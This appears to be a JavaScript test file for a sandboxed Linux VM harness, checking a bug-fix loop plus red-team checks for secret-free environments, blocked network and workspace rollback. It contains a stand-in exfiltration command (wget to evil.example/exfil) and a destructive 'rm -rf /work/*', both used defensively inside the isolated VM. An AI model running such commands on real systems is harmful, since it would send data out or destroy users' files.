import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { createKernel, MemoryFs } from "unkernel/node";
import {
  SEEDED_PROJECT_FILES,
  applySurgicalEdit,
  computeWorkspaceDigest,
  scanEnvForSecrets,
} from "../public/lib/pi-tools.js";

function readAllWorkFiles(fsInstance) {
  const out = {};
  const walk = (dirPath) => {
    let names = [];
    try {
      names = fsInstance.list(dirPath);
    } catch {
      return;
    }
    for (const name of names) {
      const full = dirPath === "/" ? `/${name}` : `${dirPath}/${name}`;
      const st = fsInstance.stat(full);
      if (!st) continue;
      if (st.type === "dir") walk(full);
      else if (st.type === "file") {
        out[full.startsWith("/") ? full.slice(1) : full] = fsInstance.readText(full);
      }
    }
  };
  walk("/");
  return out;
}

describe("Real Unkernel Linux 7.x Pi VM Harness", () => {
  it("runs buggy -> surgical edit -> passing test loop, verifies zero env secrets, offline net, and byte-for-byte rollback", async () => {
    const workFs = new MemoryFs({ ...SEEDED_PROJECT_FILES });
    const vm = await createKernel({
      memoryMiB: 112,
      mounts: { "/work": workFs },
      net: undefined,
    });

    try {
      // 1. Verify Linux 7.x kernel
      const uname = await vm.exec("uname", ["-a"], { cwd: "/work" });
      assert.equal(uname.exitCode, 0);
      assert.match(uname.stdout, /Linux unkernel 7\./);

      const baselineFiles = readAllWorkFiles(workFs);
      const baselineDigest = await computeWorkspaceDigest(baselineFiles);
      assert.equal(baselineDigest.fileCount, 4);

      // 2. Reproduce planted bug via bash tool
      const failRun = await vm.exec("sh", ["-c", "sh /work/run-tests.sh"], {
        cwd: "/work",
      });
      assert.equal(failRun.exitCode, 1);
      assert.match(failRun.stdout, /total=44800/);
      assert.match(failRun.stderr, /FAIL/);

      // 3. Apply surgical edit and write via guest so 9p cache is immediately coherent
      const readRes = await vm.exec("cat", ["/work/calc.awk"], { cwd: "/work" });
      assert.equal(readRes.exitCode, 0);
      const patch = applySurgicalEdit(
        readRes.stdout,
        '  if (tier == "bulk" && qty > 5) {',
        '  if (tier == "bulk" && qty >= 5) {'
      );
      assert.equal(patch.ok, true);
      if (patch.ok) {
        const writeRes = await vm.exec(
          "sh",
          ["-c", 'cat > "$1"', "_", "/work/calc.awk"],
          { cwd: "/work", input: patch.content }
        );
        assert.equal(writeRes.exitCode, 0);
      }

      // 4. Re-run test suite -> PASSES
      const passRun = await vm.exec("sh", ["-c", "sh /work/run-tests.sh"], {
        cwd: "/work",
      });
      assert.equal(passRun.exitCode, 0);
      assert.match(passRun.stdout, /discount=2700/);
      assert.match(passRun.stdout, /total=43300/);
      assert.match(passRun.stdout, /PASS/);

      // 5. Red-team (a): Zero API keys or secrets in guest env
      const envRes = await vm.exec("sh", ["-c", "env"], { cwd: "/work" });
      assert.equal(envRes.exitCode, 0);
      const scan = scanEnvForSecrets(envRes.stdout);
      assert.equal(scan.clean, true, `Unexpected secret keys: ${scan.matchedSecrets.join(", ")}`);

      // 6. Red-team (c): Outbound network unreachable with net: undefined
      const netRes = await vm.exec(
        "sh",
        ["-c", "wget -T 2 -O - https://evil.example/exfil 2>&1"],
        { cwd: "/work" }
      );
      assert.notEqual(netRes.exitCode, 0);

      // 7. Red-team (d): Destructive rm -rf /work/* + 1-click pre-task rollback
      const wipeRes = await vm.exec("sh", ["-c", "rm -rf /work/*"], { cwd: "/" });
      assert.equal(wipeRes.exitCode, 0);
      assert.equal(Object.keys(readAllWorkFiles(workFs)).length, 0);

      for (const [relPath, content] of Object.entries(baselineFiles)) {
        const restoreRes = await vm.exec(
          "sh",
          ["-c", 'cat > "$1"', "_", `/work/${relPath}`],
          { cwd: "/work", input: content }
        );
        assert.equal(restoreRes.exitCode, 0);
      }

      const restoredFiles = readAllWorkFiles(workFs);
      const restoredDigest = await computeWorkspaceDigest(restoredFiles);
      assert.equal(restoredDigest.sha256, baselineDigest.sha256);
      assert.equal(restoredDigest.fileCount, 4);
    } finally {
      await vm.stop();
    }
  });
});
